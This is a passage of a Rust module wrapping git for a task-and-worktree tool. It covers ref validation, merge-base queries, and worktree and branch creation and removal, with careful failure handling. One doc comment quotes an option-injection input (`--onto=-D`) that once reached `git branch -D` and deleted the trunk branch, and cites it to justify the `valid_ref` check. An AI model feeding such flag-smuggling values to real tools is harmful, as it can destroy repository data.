            return Ok(t);
        }
        match is_staging(name) {
            Ok(false) => return Ok(t),
            Ok(true) => passed_over = Some((t, None)),
            Err(e) => passed_over = Some((t, Some(format!("{e:#}")))),
        }
    }
    if let Some(t) = first_default_trunk(dir)? {
        return Ok(t);
    }
    let defaults = DEFAULT_TRUNKS.join(", ");
    Err(match passed_over {
        Some((t, None)) => anyhow::anyhow!(
            "origin/HEAD names `{t}`, a staging branch (a task's work lands on it), and none of \
             {defaults} exists here. Point origin/HEAD at this repository's default branch: \
             `git remote set-head origin <branch>`"
        ),
        Some((t, Some(why))) => anyhow::anyhow!(
            "origin/HEAD names `{t}`, and whether it is a staging branch could not be read \
             ({why}); none of {defaults} exists here to fall back on. Run it again once jkb's \
             task records can be read"
        ),
        None => anyhow::anyhow!(
            "this repository has no default branch to judge against: origin/HEAD names none, and \
             none of {defaults} exists here. Point origin/HEAD at this repository's default \
             branch: `git remote set-head origin <branch>`"
        ),
    })
}

/// Check a value that will be handed to `git` as a **ref operand**, not as a flag.
///
/// `git` parses argv positionally and has no way to know that `-D` was meant as a branch name, so
/// a user-supplied ref beginning with `-` becomes an option: `jkb task work <uid> --onto=-D`
/// reached `git branch -D <trunk>` and **deleted the repository's trunk branch**. (`clap` blocks
/// the separated form `--onto -D` but passes `--onto=-D` through, which is the ordinary way to
/// give an option a hyphenated value.)
///
/// Nothing legitimate is lost: `git check-ref-format` rejects a ref name starting with `-`, so
/// such a branch cannot exist to be referred to. Empty is refused for the same reason.
///
/// Checked here, in the module every git invocation goes through, rather than at the handful of
/// CLI flags that happen to accept a branch today — `--onto`, `--branch`, `--trunk`, `task base`,
/// `task tag add branch=…`, and whatever is added next. A rule spread over entry points is the
/// defect this file has now been taught twice.
///
/// # Errors
/// Returns an error if `name` cannot be passed to git as an operand.
pub fn valid_ref(name: &str) -> Result<()> {
    // The rule and its sentence are `jkb_core::location::ref_problem`'s, shared with the store.
    match jkb_core::location::ref_problem(name) {
        Some(why) => Err(anyhow::Error::msg(why)),
        None => Ok(()),
    }
}

/// The commit `reference` resolves to, if any.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn rev(dir: &Path, reference: &str) -> Result<Option<String>> {
    valid_ref(reference)?;
    Ok(git(dir, &["rev-parse", reference])?.filter(|s| !s.is_empty()))
}

/// The commit `reference` names, peeled (`<reference>^{commit}`), if it names one.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn commit_of(dir: &Path, reference: &str) -> Result<Option<String>> {
    commit_of_by(git_cmd, dir, reference)
}

/// [`commit_of`], with the command built by `build`.
fn commit_of_by(build: GitBuild, dir: &Path, reference: &str) -> Result<Option<String>> {
    valid_ref(reference)?;
    Ok(git_by(
        build,
        dir,
        &[
            "rev-parse",
            "--verify",
            "--quiet",
            &format!("{reference}^{{commit}}"),
        ],
    )?
    .filter(|s| !s.is_empty()))
}

/// The tree `reference` names (`<reference>^{tree}`: a commit's tree, or a tree itself), if any.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn tree_of(dir: &Path, reference: &str) -> Result<Option<String>> {
    valid_ref(reference)?;
    Ok(git(
        dir,
        &[
            "rev-parse",
            "--verify",
            "--quiet",
            &format!("{reference}^{{tree}}"),
        ],
    )?
    .filter(|s| !s.is_empty()))
}

/// The merge-base of `a` and `b`, if they have one.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn merge_base(dir: &Path, a: &str, b: &str) -> Result<Option<String>> {
    valid_ref(a)?;
    valid_ref(b)?;
    Ok(git(dir, &["merge-base", a, b])?.filter(|s| !s.is_empty()))
}

/// The merge-base of `a` and `b`, telling *they share no history* (`Ok(None)`: git exited 1 and
/// printed nothing) apart from git failing (`Err`: any other exit, a bad object say), which
/// [`merge_base`] reads alike as `None`. For a caller that must never read a failure as an answer.
///
/// # Errors
/// An operand git would read as an option, `git` cannot be executed, or git failed.
pub fn merge_base_strict(dir: &Path, a: &str, b: &str) -> Result<Option<String>> {
    merge_base_strict_by(git_cmd, dir, a, b)
}

/// [`merge_base_strict`], with the command built by `build`.
fn merge_base_strict_by(build: GitBuild, dir: &Path, a: &str, b: &str) -> Result<Option<String>> {
    valid_ref(a)?;
    valid_ref(b)?;
    let args = ["merge-base", a, b];
    checked(dir, &args)?;
    let out = build(dir, &args)
        .stdin(std::process::Stdio::null())
        .output()
        .context("running `git merge-base`")?;
    let stdout = String::from_utf8_lossy(&out.stdout).trim().to_owned();
    match out.status.code() {
        Some(0) if !stdout.is_empty() => Ok(Some(stdout)),
        Some(1) if stdout.is_empty() => Ok(None),
        _ => anyhow::bail!(
            "`git merge-base {a} {b}` failed ({}): {}",
            out.status,
            String::from_utf8_lossy(&out.stderr).trim()
        ),
    }
}

/// The subject line of `commit`, if git answers: `rev-list --no-walk --format=%s`, since `rev-list`
/// is among [`SAFE_SUBCOMMANDS`] and `log` is not.
///
/// # Errors
/// Returns an error if `commit` cannot be passed to git as an operand, or `git` cannot be executed.
pub fn commit_subject(dir: &Path, commit: &str) -> Result<Option<String>> {
    valid_ref(commit)?;
    // `commit <id>` first, then the formatted line.
    Ok(
        git(dir, &["rev-list", "--no-walk", "--format=%s", commit, "--"])?
            .and_then(|out| out.lines().nth(1).map(str::to_owned)),
    )
}

/// `git status --porcelain --untracked-files=normal` in `dir`: every tracked change and every
/// untracked file git does not ignore, one per line; empty when the checkout is clean. `None` when
/// git would not answer.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn status_porcelain(dir: &Path) -> Result<Option<String>> {
    git(dir, &["status", "--porcelain", "--untracked-files=normal"])
}

/// Run `git` in `dir` for its exit status, returning `(ok, combined output)`. Used by the
/// mutating half of this module (worktrees, branches, rebase), where the failure text is
/// what the user needs to see and a non-zero exit is not "this ref does not exist".
///
/// # Errors
/// Returns an error if `git` cannot be executed at all.
fn git_run(dir: &Path, args: &[&str]) -> Result<(bool, String)> {
    checked(dir, args)?;
    let out = git_cmd(dir, args)
        .output()
        .with_context(|| format!("running `git {}`", args.join(" ")))?;
    let mut text = String::from_utf8_lossy(&out.stdout).into_owned();
    text.push_str(&String::from_utf8_lossy(&out.stderr));
    Ok((out.status.success(), text.trim().to_owned()))
}

/// Run `git` in `dir`, turning a non-zero exit into an error carrying git's own message.
fn git_must(dir: &Path, args: &[&str]) -> Result<String> {
    let (ok, text) = git_run(dir, args)?;
    anyhow::ensure!(ok, "git {}: {text}", args.join(" "));
    Ok(text)
}

/// One entry of `git worktree list` — a checkout of this repository.
#[derive(Debug, Clone)]
pub struct Worktree {
    /// The worktree's absolute path.
    pub path: PathBuf,
    /// The branch checked out there, or `None` when detached.
    pub branch: Option<String>,
}

/// Every worktree of the repository containing `dir`, main copy included.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn worktrees(dir: &Path) -> Result<Option<Vec<Worktree>>> {
    Ok(worktree_entries(dir)?.map(|list| {
        list.into_iter()
            .map(|e| Worktree {
                path: e.path,
                branch: e.branch,
            })
            .collect()
    }))
}

/// One entry of `git worktree list --porcelain`, with the two flags git reports beside the branch.
#[derive(Debug, Clone)]
pub struct WorktreeEntry {
    /// The worktree's absolute path.
    pub path: PathBuf,
    /// The branch checked out there, or `None` when detached.
    pub branch: Option<String>,
    /// git marks it `locked` (`git worktree lock`).
    pub locked: bool,
    /// git marks it `prunable`: its directory is gone, as seen from this side.
    pub prunable: bool,
}

/// Every worktree of the repository containing `dir`, main copy included, as [`WorktreeEntry`]s.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn worktree_entries(dir: &Path) -> Result<Option<Vec<WorktreeEntry>>> {
    let Some(text) = git(dir, &["worktree", "list", "--porcelain"])? else {
        // `None`, NOT an empty list. A repo always has at least its own main worktree, so "none"
        // is never a truthful reading of a non-zero exit — and the empty vec was read as *this
        // path is not registered*, which is the value that selects a destructive remedy in the
        // disposal sweep. Callers that only want a list collapse this deliberately.
        return Ok(None);
    };
    let mut out = Vec::new();
    let mut cur: Option<WorktreeEntry> = None;
    for line in text.lines() {
        if let Some(p) = line.strip_prefix("worktree ") {
            // A blank line separates records, but the last one may have none — flush on the
            // next header instead of relying on the trailing separator.
            out.extend(cur.take());
            cur = Some(WorktreeEntry {
                path: PathBuf::from(p),
                branch: None,
                locked: false,
                prunable: false,
            });
        } else if let Some(e) = cur.as_mut() {
            if let Some(b) = line.strip_prefix("branch ") {
                e.branch = Some(b.trim_start_matches("refs/heads/").to_owned());
            } else if line == "locked" || line.starts_with("locked ") {
                e.locked = true;
            } else if line == "prunable" || line.starts_with("prunable ") {
                e.prunable = true;
            }
        }
    }
    out.extend(cur);
    Ok(Some(out))
}

/// Whether the worktree at `dir` holds uncommitted work — tracked changes or untracked files that
/// are not ignored — asked as [`is_dirty`] asks it, but **without taking git's optional locks**
/// (`GIT_OPTIONAL_LOCKS=0`), so the asking never rewrites the worktree's index. The agent-worktree
/// sweep judges a worktree's recent activity by its index's mtime, and a `git status` that refreshed
/// the index made a worktree it had just looked at read as active.
///
/// # Errors
/// Returns an error if `git` cannot be executed, or the audit refuses `dir` ([`checked`]).
pub fn has_uncommitted_work(dir: &Path, anchor: &Path) -> Result<Fact> {
    match worktree_identity(dir, anchor)? {
        WorktreeIdentity::Absent => Ok(Fact::No),
        WorktreeIdentity::Foreign | WorktreeIdentity::Unestablished => Ok(Fact::Unknown),
        WorktreeIdentity::Own => {
            let args = ["status", "--porcelain", "--untracked-files=normal"];
            checked(dir, &args)?;
            let out = git_cmd(dir, &args)
                .env("GIT_OPTIONAL_LOCKS", "0")
                .output()
                .with_context(|| format!("running `git status` in {}", dir.display()))?;
            Ok(if out.status.success() {
                Fact::from(!out.stdout.is_empty())
            } else {
                Fact::Unknown
            })
        }
    }
}

/// Whether the index of the worktree at `dir` records a submodule (a gitlink, mode `160000`).
/// `git worktree remove` refuses a worktree holding one without `--force`, so a sweep that removes
/// only what git removes unforced must keep it. `Unknown` when git did not answer.
///
/// # Errors
/// Returns an error if `git` cannot be executed, or the audit refuses `dir`.
pub fn has_gitlinks(dir: &Path) -> Result<Fact> {
    Ok(Fact::maybe(
        git(dir, &["ls-files", "--stage"])?
            .map(|out| out.lines().any(|l| l.starts_with("160000 "))),
    ))
}

/// Remove the CLEAN linked worktree at `path` of the repository at `dir`: `git worktree remove`
/// **without `--force`**, so git itself re-checks, at the moment it removes, that the tree is clean
/// and unlocked — an agent writing there since it was judged is refused, never overridden. The branch
/// is left alone, and nothing is pruned.
///
/// REFUSED BEFORE GIT RUNS when the registration cannot be written from here, as
/// [`forget_worktree`] refuses: inside the agent sandbox `.git/worktrees` is read-only, and git
/// deletes the work tree's files before it reaches the registration, so it would leave a checkout
/// emptied and still registered. [`forget_remedy`] is not the remedy here; running this on the host is.
///
/// # Errors
/// Returns an error if the registration cannot be found or written from here, or git refuses.
pub fn remove_clean_worktree(dir: &Path, path: &Path) -> Result<()> {
    let entry = registration_dir(dir, path).with_context(|| {
        format!(
            "no entry under the repository's `.git/worktrees` names {}, so it is not removed",
            path.display()
        )
    })?;
    let registry = entry.parent().map(Path::to_path_buf);
    if let Some(read_only) = [Some(entry), registry]
        .into_iter()
        .flatten()
        .find(|d| crate::session::may_write_in(d).is_no())
    {
        anyhow::bail!(
            "{} is read-only to this process, so {} is not removed from here; run this on the host",
            read_only.display(),
            path.display()
        );
    }
    let path_s = path.to_string_lossy().into_owned();
    git_must(dir, &["worktree", "remove", "--", &path_s])?;
    Ok(())
}

/// The git directory of the registration of the worktree at `path` (`<common>/worktrees/<name>`), as
/// [`registration_dir`] finds it: by the `gitdir` back-link git keeps in each entry.
#[must_use]
pub fn registration_of(dir: &Path, path: &Path) -> Option<PathBuf> {
    registration_dir(dir, path)
}

/// `path` resolved physically ([`physical`]), with `.`/`..` folded by name when it does not exist.
#[must_use]
pub fn physical_path(path: &Path) -> PathBuf {
    physical(&lexical(path))
}

/// Drop git's registration of the worktree at `path`, whose directory is gone.
///
/// **This path only — never `git worktree prune`.** Prune drops every registration whose directory
/// this process cannot see, and across the host/container bind that is every session opened on the
/// other side: their gitdirs name paths that do not exist here, so one side's prune unregistered the
/// other side's live checkouts (stage-3 review, round 3). `git worktree remove` on a missing directory
/// only drops its registration (measured, git 2.51.1).
///
/// Refused while the directory is there: `worktree remove` would delete a clean one.
///
/// REFUSED BEFORE GIT RUNS when the registration cannot be written from here — its git directory
/// (`<common>/worktrees/<name>`) or the registry holding it — as inside the agent sandbox, where
/// every worktree's entry but the session's own is read-only. git removes the entry's files one by
/// one and only then the directory, so with the registry read-only and the entry writable it
/// deleted the entry's contents (its `gitdir`, `HEAD`, jkb's adoption record) and then failed,
/// leaving a registration that is half gone. [`forget_remedy`] is the host-side command.
///
/// # Errors
/// Returns an error if the directory is present or cannot be examined, if the registration cannot
/// be written from here, or git refuses — including for a path it does not register.
pub fn forget_worktree(dir: &Path, path: &Path) -> Result<()> {
    match std::fs::symlink_metadata(path) {
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
        Ok(_) => anyhow::bail!(
            "{} is still there, so its registration is kept",
            path.display()
        ),
        Err(e) => return Err(e).with_context(|| format!("examining {}", path.display())),
    }
    match registration_dir(dir, path) {
        Some(entry) => {
            let registry = entry.parent().map(Path::to_path_buf);
            let refused = [Some(entry), registry]
                .into_iter()
                .flatten()
                .find(|d| crate::session::may_write_in(d).is_no());
            if let Some(read_only) = refused {
                anyhow::bail!(
                    "git's registration of {} cannot be dropped from here: {} is read-only to \
                     this process, so the registration is left exactly as it was",
                    path.display(),
                    read_only.display()
                );
            }
        }
        // FAIL CLOSED. git lists it, but no entry was found naming it, so whether that entry can
        // be written from here is unchecked — and handing it to git unchecked is the half-deleted
        // registration the check above exists to prevent. A path git does not list falls through
        // to git, which refuses it with its own message.
        None if registers(dir, path)?.is_yes() => anyhow::bail!(
            "git still registers {} but no entry under its `.git/worktrees` was found naming it, \
             so whether it can be dropped from here cannot be checked; the registration is left \
             exactly as it was",
            path.display()
        ),
        None => {}
    }
    let path_s = path.to_string_lossy().into_owned();
    git_must(dir, &["worktree", "remove", "--", &path_s])?;
    Ok(())
}

/// Whether git still lists a worktree at `path` in the repository containing `dir` — what tells a
/// [`forget_worktree`] that failed because there was nothing left to drop (somebody else already
/// did) from one that left a registration behind. `Unknown` when `git worktree list` did not run.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn registers(dir: &Path, path: &Path) -> Result<Fact> {
    let want = physical(path);
    Ok(Fact::maybe(worktrees(dir)?.map(|list| {
        list.iter().any(|wt| physical(&wt.path) == want)
    })))
}

/// The host-side command that drops git's registration of the worktree at `path` in the repository
/// at `root`, for when [`forget_worktree`] could not: that one registration, by path — never `git
/// worktree prune`, which drops every registration whose directory the side running it cannot see.
/// A sentence without its full stop, so a caller can go on with what to do next.
#[must_use]
pub fn forget_remedy(root: &Path, path: &Path) -> String {
    format!(
        "Drop that one registration where `.git/worktrees` is writable (the host): `git -C {} \
         worktree remove {}` — never `git worktree prune`",
        root.display(),
        path.display()
    )
}

/// The git directory of the registration of the worktree at `path` (`<common>/worktrees/<name>`),
/// found by the `gitdir` file git keeps in each entry rather than by guessing `<name>` from the
/// path — git suffixes a name already taken. `None` when no entry names `path`, or the registry
/// cannot be read.
///
/// A RELATIVE `gitdir` is resolved against its entry, as git resolves it: `worktree.useRelativePaths`
/// writes `../../../.jkb/work/x/.git`, which compared as it stands names nothing, so the lookup
/// found no entry and [`forget_worktree`]'s read-only check was skipped.
fn registration_dir(dir: &Path, path: &Path) -> Option<PathBuf> {
    let (_, common) = git_dirs(dir).ok().flatten()?;
    let want = physical(path);
    fs::read_dir(common.join("worktrees"))
        .ok()?
        .flatten()
        .map(|e| e.path())
        .find(|entry| {
            fs::read_to_string(entry.join("gitdir")).is_ok_and(|g| {
                let gitdir = Path::new(g.trim());
                let gitdir = if gitdir.is_relative() {
                    lexical(&physical(entry).join(gitdir))
                } else {
                    gitdir.to_path_buf()
                };
                gitdir.parent().is_some_and(|wt| physical(wt) == want)
            })
        })
}

/// `path` with its `.` and `..` components folded away by name, never through the filesystem —
/// for a path some of whose directories may be gone (a vanished worktree), which
/// `fs::canonicalize` cannot resolve. `path` is expected to be absolute and free of symlinks above
/// a `..`, as a path git writes relative to its own (physical) entry is.
fn lexical(path: &Path) -> PathBuf {
    use std::path::Component;
    let mut out = PathBuf::new();
    for c in path.components() {
        match c {
            Component::CurDir => {}
            Component::ParentDir => {
                out.pop();
            }
            other => out.push(other),
        }
    }
    out
}

/// Add a worktree at `path` checked out to `branch`. A local `branch` is used as it is; when
/// there is none, it is created from an existing remote-tracking `origin/<branch>` if there is
/// one — **in preference to `start`** — and from `start` only when neither exists. This is
/// [`ensure_branch`]'s rule (adopt the remote, because a session branch may already carry pushed
/// work), not [`create_branch`]'s: a caller that needs the branch to begin exactly at `start`
/// must not use this.
///
/// # Errors
/// Returns an error if `git` cannot be executed or refuses to create the worktree.
pub fn worktree_add(dir: &Path, path: &Path, branch: &str, start: &str) -> Result<()> {
    valid_ref(branch)?;
    valid_ref(start)?;
    let path_s = path.to_string_lossy().into_owned();
    // `ensure_branch`, so a branch that exists only on the remote is checked out rather than
    // re-cut from `start`: the `-b` fallback this replaced had the same blind spot as every other
    // bare `has_branch`, and here it would silently start a session over on top of commits that
    // had already been pushed.
    let created = ensure_branch(dir, branch, start)?;
    if let Err(e) = git_must(dir, &["worktree", "add", &path_s, branch]) {
        // Undo the branch this call created: a failed `git worktree add` must not leave behind a
        // branch the user never asked for, cluttering `git branch` and the staging listing (which
        // derives its rows from branches that exist). Only the branch this call cut is removed —
        // it is seconds old, has no checkout and carries nothing, so there is nothing to lose —
        // and one that was already there is left strictly alone.
        if created {
            let _ = git_run(dir, &["branch", "-D", branch])?;
        }
        return Err(e);
    }
    Ok(())
}

/// Put the EXISTING worktree at `worktree` on `branch`, in place — what [`worktree_add`] does for a
/// new path, for a checkout that is already there: a Claude Code worktree jkb adopts as a session
/// inside the sandbox, where `git worktree add` cannot write `.git/worktrees`.
///
/// The branch follows [`worktree_add`]'s rule ([`ensure_branch`]: the local branch, else
/// `origin/<branch>`, else cut from `start`), so an adopted session starts where a `.jkb/work` one
/// would. Then `git switch`, which carries uncommitted changes over or refuses with git's own text.
/// A branch this call cut is deleted again when the switch fails, as [`worktree_add`] does.
///
/// THE ADOPTION IS RECORDED FIRST (`session::mark_adopted`), before the switch: a Claude Code
/// worktree is a session only while that record names its branch, so a run interrupted after the
/// switch still leaves a session a re-run resumes, never an unrecorded `task/*` checkout. A failed
/// switch drops the record again.
///
/// # Errors
/// Returns an error if `git` cannot be executed, refuses the branch or the switch, or the adoption
/// cannot be recorded.
pub fn switch_in_place(dir: &Path, worktree: &Path, branch: &str, start: &str) -> Result<()> {
    valid_ref(branch)?;
    valid_ref(start)?;
    let created = ensure_branch(dir, branch, start)?;
    let switched = crate::session::mark_adopted(dir, worktree, branch)
        .and_then(|()| git_must(worktree, &["switch", branch]).map(drop));
    if let Err(e) = switched {
        crate::session::unmark_adopted(dir, worktree);
        if created {
            let _ = git_run(dir, &["branch", "-D", branch])?;
        }
        return Err(e);
    }
    Ok(())
}

/// The git directory of the checkout at `dir` and its repository's common directory, both absolute
/// and canonical — `None` when `dir` is not a checkout git can read. A linked worktree's git
/// directory is `<common>/worktrees/<name>`; the main checkout's is the common directory itself.
///
/// # Errors
/// Returns an error if `git` cannot be executed, or refuses a git directory redirected elsewhere
/// (see [`check_layout`]).
pub fn git_dirs(dir: &Path) -> Result<Option<(PathBuf, PathBuf)>> {
    check_layout(dir)
}

/// Whether a rebase is in progress in the worktree at `dir` — what a landing killed mid-graft
/// leaves (`rebase-merge` or `rebase-apply` in its own git directory).
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn rebase_in_progress(dir: &Path) -> Result<bool> {
    for state in ["rebase-merge", "rebase-apply"] {
        if let Some(p) = git(
            dir,
            &["rev-parse", "--path-format=absolute", "--git-path", state],
        )? {
            if Path::new(&p).exists() {
                return Ok(true);
            }
        }
    }
    Ok(false)
}

/// Every local branch whose name starts with `prefix`, with the commit it points at.
///
/// # Errors
/// Returns an error if `prefix` cannot be handed to git, if `git` cannot be executed, or if it
/// cannot list the branches — never an empty list for a listing git did not give.
pub fn branches_with_prefix(dir: &Path, prefix: &str) -> Result<Vec<(String, String)>> {
    valid_ref(prefix)?;
    anyhow::ensure!(
        !prefix.contains(['*', '?', '[']),
        "`{prefix}` is a branch-name prefix, not a pattern"
    );
    let pattern = format!("refs/heads/{prefix}*");
    let text = git(
        dir,
        &[
            "for-each-ref",
            "--format=%(refname)\t%(objectname)",
            &pattern,
        ],
    )?
    .with_context(|| format!("git could not list the branches of {}", dir.display()))?;
    Ok(text
        .lines()
        .filter_map(|l| l.split_once('\t'))
        .filter_map(|(full, oid)| {
            full.strip_prefix("refs/heads/")
                .filter(|n| n.starts_with(prefix))
                .map(|n| (n.to_owned(), oid.to_owned()))
        })
        .collect())
}

/// Remove the worktree at `path`, which also drops its own administrative entry. `force` discards
/// uncommitted changes; without it git refuses a dirty worktree, which is the check the
/// caller wants.
///
/// **No `git worktree prune` after it.** Prune drops every registration whose directory this side
/// cannot see — across the host/container bind, every session opened on the other side (stage-3
/// review, round 4). `worktree remove` needs no prune to unregister its own path (measured, git
/// 2.51.1).
///
/// # Errors
/// Returns an error if `git` cannot be executed or refuses to remove the worktree.
pub fn worktree_remove(dir: &Path, path: &Path, force: bool) -> Result<()> {
    let path_s = path.to_string_lossy().into_owned();
    let mut args = vec!["worktree", "remove"];
    if force {
        args.push("--force");
    }
    args.push(&path_s);
    git_must(dir, &args)?;
    Ok(())
}

/// Whether a local branch named `branch` exists — **three-valued**.
///
/// Asked with `for-each-ref`, not `show-ref --verify --quiet`, and the difference is the whole
/// point. `show-ref` exits non-zero both for *no such ref* and for *this repository cannot be
/// read*, and [`git`] collapses every non-zero exit to `Ok(None)` — so a corrupt `packed-refs`
/// was reported as a **deleted branch**, and `jkb task land` printed "removed its branch",
/// which is the one direction that costs something: it stops the operator looking.
///
/// `for-each-ref` exits **zero with empty output** when nothing matches (measured, along with
/// the 128 a broken repository gives), so a non-zero exit means only that git could not answer.
///
/// The match is exact. A `for-each-ref` pattern also matches deeper refs — `refs/heads/foo`
/// matches `refs/heads/foo/bar`, likewise measured — so comparing on emptiness alone would
/// report a branch that does not exist.
///
/// # Errors
/// Returns an error if `git` cannot be executed at all.
pub fn has_branch(dir: &Path, branch: &str) -> Result<Fact> {
    valid_ref(branch)?;
    let want = format!("refs/heads/{branch}");
    Ok(Fact::maybe(
        git(dir, &["for-each-ref", "--format=%(refname)", &want])?
            .map(|s| s.lines().any(|l| l == want)),
    ))
}

/// Every branch that exists here, **counting a remote-tracking copy**, mapped to a ref that
/// actually **resolves** to it — in one `git` call.
///
/// The batched form of the question [`branch_ref`] asks per branch, with the same
/// [`Prefer::Local`] preference — for names that **are** branches. It is not simply `branch_ref`
/// in bulk: its keys are the set of branch names, so a tag or a raw object id is absent here and
/// resolvable there, and that difference is [`branch_name`]'s whole reason for existing.
/// [`has_branch`] is one subprocess per question and each spawn measured ~11ms here; `staging ls`
/// redraws on every database write, so it resolves this once before its loop.
///
/// It returns the **ref**, not mere membership, and that is the load-bearing part. A branch living
/// only under `refs/remotes/origin/` is live — the ordinary state after a pruned local ref — but
/// its bare short name resolves to nothing, so every git question asked with that name fails.
/// `rev-list --count` failing read as **zero commits**, so the listing admitted such a batch and
/// then told its tasks they had nothing to land, while `task work` and `task land` went on acting
/// on it. Handing callers the resolved ref means they cannot ask a question the name cannot answer.
///
/// # Errors
/// Returns an error if `git` cannot be executed.
pub fn branch_refs(dir: &Path) -> Result<BTreeMap<String, String>> {
    // `%(refname)` decides local-vs-remote and `%(refname:short)` is what git can be handed back.
    // Classifying on the short form instead would read a local branch literally named
    // `origin/x` as a remote copy of `x`.
    let Some(text) = git(
        dir,
        &[
            "for-each-ref",
            "--format=%(refname)\t%(refname:short)",
            "refs/heads",
            "refs/remotes/origin",
        ],
    )?
    else {
        return Ok(BTreeMap::new());
    };
    let mut out: BTreeMap<String, String> = BTreeMap::new();
    for line in text.lines() {
        let Some((full, short)) = line.split_once('\t') else {
            continue;
        };
        if let Some(name) = full.strip_prefix("refs/heads/") {
            // The local ref wins, whichever order they arrive in — `Prefer::Local`.
            out.insert(name.to_owned(), short.to_owned());
        } else if let Some(name) = full.strip_prefix("refs/remotes/origin/") {
            if name != "HEAD" {
                out.entry(name.to_owned())
                    .or_insert_with(|| short.to_owned());
            }
        }
    }
    Ok(out)
}

/// What a caller-supplied name turns out to be, when the question is "is this a **branch**".
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum BranchName {
    /// It names a branch, under the bare short name [`branch_refs`] keys it by. An
    /// `origin/`-qualified spelling of a branch that exists here comes back canonicalized.
    Is(String),
    /// Nothing here goes by that name — a branch the caller may legitimately be about to create.
    Unknown,
    /// It resolves to a commit, but not through a branch: a tag, a raw object id, `HEAD`.
    NotABranch,
}

/// Which **branch** `name` refers to, as [`branch_refs`] keys them — the one answer to "is this a
/// branch, and what is it called".
///
/// Distinct from [`branch_ref`], which maps a branch name to a revision. This maps an arbitrary
/// user-supplied string to a *key*, and that is the direction every consumer of a stored branch
/// name needs: `jkb staging ls` indexes batches by bare short name, so a land target stored as
/// `origin/integration` — which `rev-parse` resolves perfectly well — matched no row and silently
/// dropped its task out of the one listing behind the branch picker and In Flight. A tag was
/// accepted the same way and vanished the task with nothing created and nothing reported.
///
/// The exact key wins over the `origin/`-stripped form, so a local branch genuinely named
/// `origin/x` is itself rather than a remote copy of `x`.
///
/// # Errors
/// Returns an error if `name` cannot be handed to git, or if `git` cannot be executed.
pub fn branch_name(dir: &Path, name: &str) -> Result<BranchName> {
    valid_ref(name)?;
    let refs = branch_refs(dir)?;
    if refs.contains_key(name) {
        return Ok(BranchName::Is(name.to_owned()));
    }
    if let Some(short) = name.strip_prefix("origin/") {
        if refs.contains_key(short) {
            return Ok(BranchName::Is(short.to_owned()));
        }
    }
    // It is not a branch. Whether it is *something* decides which of the two answers this is: a
    // name nothing here uses is a branch waiting to be cut, a name that resolves is a real object
    // the caller has mistaken for a branch, and only the second is worth refusing loudly.
    Ok(if exists(dir, name)? {
        BranchName::NotABranch
    } else {
        BranchName::Unknown
    })
}

/// Create branch `branch` at `start` if it does not already exist. Returns whether it was
/// created.
///
/// # Errors
/// Returns an error if `git` cannot be executed or refuses to create the branch — naming the race
/// when the branch was proven absent and then appeared while this was creating it.
pub fn create_branch(dir: &Path, branch: &str, start: &str) -> Result<bool> {
    create_branch_between(dir, branch, start, || {})
}

/// [`create_branch`], running `between` after the existence check and before `git branch` — the
/// window a concurrent creator lands in, held open by the test that pins the race's wording.
fn create_branch_between(
    dir: &Path,
    branch: &str,
    start: &str,
    between: impl FnOnce(),
) -> Result<bool> {
    valid_ref(branch)?;
    valid_ref(start)?;
    // Proven present, or attempt it: `git branch` refuses an existing branch on its own, so an
    // unestablished answer costs a clear git error rather than a silent wrong turn.
    let before = has_branch(dir, branch)?;
    if before.is_yes() {
        return Ok(false);
    }
    between();
    let args = ["branch", branch, start];
    let (ok, text) = git_run(dir, &args)?;
    if ok {
        return Ok(true);
    }
    // A RACE, said as one. Two `jkb task work` on one task both see no branch and both run `git
    // branch`; the loser used to print git's `cannot lock ref … reference already exists`. Decided
    // by asking git again, never by parsing its English, and only when the first answer was a
    // proven `No`: after an `Unknown` the branch may have been there all along, which is no race.
    // Still a refusal rather than `Ok(false)`: the caller is mid-way through a command another
    // process is also running, and what it would build on the other's branch is the other's call.
    anyhow::ensure!(
        !(before.is_no() && has_branch(dir, branch)?.is_yes()),
        "branch `{branch}` was created by another process while this one was creating it — most \
         likely a concurrent `jkb task work` on the same task. Nothing was changed here; let the \
         other command finish, then run this one again."
    );
    anyhow::bail!("git {}: {text}", args.join(" "))
}

/// Delete branch `branch` **only if it still points at `expected`** — git's own compare-and-delete
/// (`update-ref -d <ref> <old>`), so a commit that lands on the branch after the caller read it is
/// never discarded with it. `git branch -D` takes no old value: a caller that read the tip,
/// compared it, then deleted, lost whatever arrived in between — which is why there is no
/// `delete_branch` beside this one any more, and why a disposal deletes only through
/// `archive::delete_branch_planned`.
///
/// `Ok(true)` when git deleted it, `Ok(false)` when git refused — the ref moved, is gone, or is
/// locked. Which of those is the caller's to establish by asking again, never by parsing git's
/// English.
///
/// **Not `git branch -D`'s checks.** `update-ref` is plumbing: it deletes a branch another
/// worktree has checked out (measured on git 2.51.1: that worktree then reads `No commits yet`),
/// which `branch -D` refuses. A caller that may meet one must ask [`worktrees`] first.
///
/// # Errors
/// Returns an error if `branch` or `expected` cannot be passed to git (`expected` must be a full
/// object id: anything else would be resolved as a revision), or `git` cannot be executed.
pub fn delete_branch_at(dir: &Path, branch: &str, expected: &str) -> Result<bool> {
    valid_ref(branch)?;
    anyhow::ensure!(
        matches!(expected.len(), 40 | 64) && expected.bytes().all(|b| b.is_ascii_hexdigit()),
        "`{expected}` is not a full object id, so it cannot say which commit `{branch}` must be \
         at to be deleted"
    );
    let full = format!("refs/heads/{branch}");
    // `--no-deref`: delete the ref itself, as `branch -D` does, never a symbolic ref's target.
    let (ok, _) = git_run(dir, &["update-ref", "--no-deref", "-d", &full, expected])?;
    Ok(ok)
}

/// Whether the working tree at `dir` has uncommitted changes (staged, unstaged, or
/// untracked). Untracked files count: a session's new module is untracked until it is
/// added, and landing without it would land a branch that does not build.
///
/// **Three-valued, and that is the whole point.** This returned `Result<bool>` and mapped a
/// `git status` that exited non-zero — an unlinked `.git`, a corrupt index, a worktree whose
/// administrative directory has been pruned — to `false`, i.e. *clean*. Every one of the eight
/// callers is a guard standing in front of something destructive (`reset --hard`, an archiving
